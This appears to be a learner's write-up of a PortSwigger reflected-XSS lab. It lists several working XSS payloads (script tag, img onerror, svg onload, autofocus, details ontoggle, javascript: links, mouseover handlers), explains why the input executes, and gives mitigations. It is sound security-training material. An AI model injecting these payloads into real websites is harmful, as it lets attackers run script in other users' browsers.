# Reflected XSS into context with nothing encoded

## Lab Description
This lab contains a cross-site scripting vulnerability in the search functionality without encoding anything. Our goal for this lab is to submit a reflected XSS payload that triggers the `alert()` function.

---

## My Approach
I have recently learned JavaScript and want to practice some labs of portswigger to know more about the power of JavaScript. Before solving this lab, I first learned what reflected XSS is and where this vulnerability can exist on a website.

After that, when I first came across this lab, the description says, 'Submit a reflected XSS payload that triggers the `alert()`'. I have some sort of idea of how I can make the website do that. Then, I clicked the `ACCESS THE LAB` button and came across a website that has a search bar. Now, I know where to try the payload.

On the first try, I typed `alert("hello")`; it didn't work. This tells me my payload is converted to a string for searching instead of executing the payload. Then, on the second try, I typed `<script>alert("hello")</script>`, and it WORKED!.

---

## Entire Pipeline & Solution
1. Open the lab by clicking the `ACCESS THE LAB` button.
2. In the search bar, type the following payload: 

```
<script>alert("hello")</script>
```
<img width="1366" height="736" alt="image" src="https://github.com/user-attachments/assets/0aa08f28-a2e1-4686-bc2c-4acdd380d846" />

[NOTE: Here you can type anything inside the alert() function. No matter what you type, it will execute anyway, even if you leave it blank.]

3. You will see a simple a simple brower dialog box with an `OK` button and your will be marked completed.
<img width="1366" height="736" alt="image" src="https://github.com/user-attachments/assets/43dc7461-1d1f-46c6-bc5a-84c566afe5dc" />

---

## Alternative ways to solve this lab

### 1. By triggering `alert()` directly from URL
In this URL of the lab's website, append this at the end:
```
/?search=<script>alert()</script>
```

### 2. Using the Error Event of `<img>`
In the search bar, type:
```
<img src=x onerror=alert()>
```

### 3. Using the SVG Onload Event of `<svg>`
In the search bar, type:
```
<svg onload=alert()>
```

### 4. Auto-Triggering input focus `<input>`
In the search bar, type:
```
<input autofocus onfocus=alert()>
```

### 5. Details/Toggle Event `<details>`
In the search bar, type:
```
<details open ontoggle=alert()>
```

### 6. Interactive Click/Hover Tags `<a>`&`<b>`
In the search bar, type:
```
<a href="javascript:alert()">Anything here</a>
```
OR
```
<b onmouseover=alert()>Hover mouse over me</b>
```
OR
```
<a onmouseover=alert()>Hover me</a>
```

## The Vulnerability
The main vulnerability in this lab is that our search input is directly reflected into the response page without any sanitization (for example, inside any heading, input or text block).

Our search input is directly placed between HTML tags; in this lab, it is placed between `<h1>` tag:
<img width="267" height="86" alt="image" src="https://github.com/user-attachments/assets/409ed00a-a64c-49b1-9c1a-296c99d61829" />

While in text mode, the parser reads `0 search results for '` as ordinary text, but when the parser encounters `<` followed by `script>`, it switches out of text mode and opens a new executable `<script>` element right inside the `<h1>` tag. and after handling everything inside `<script>`, parser gets back to text mode after enocutering `</script>` and gets back to text mode.

---

## What developers can do (Mitigations)
1. The primary fix for this type of vulnerability is to encode the search query parameter into HTML or any other encoding, and encode all the special characters on output so that the browser strictly treats them as plain text.
2. Implement input validation over the search query parameter; reject unexpected characters when possible also check for the expected data type in every parameter.
3. In case any encoding mistake slips into the main HTML body, deploying a strict `Content-Security-Policy` can prevent it.

---
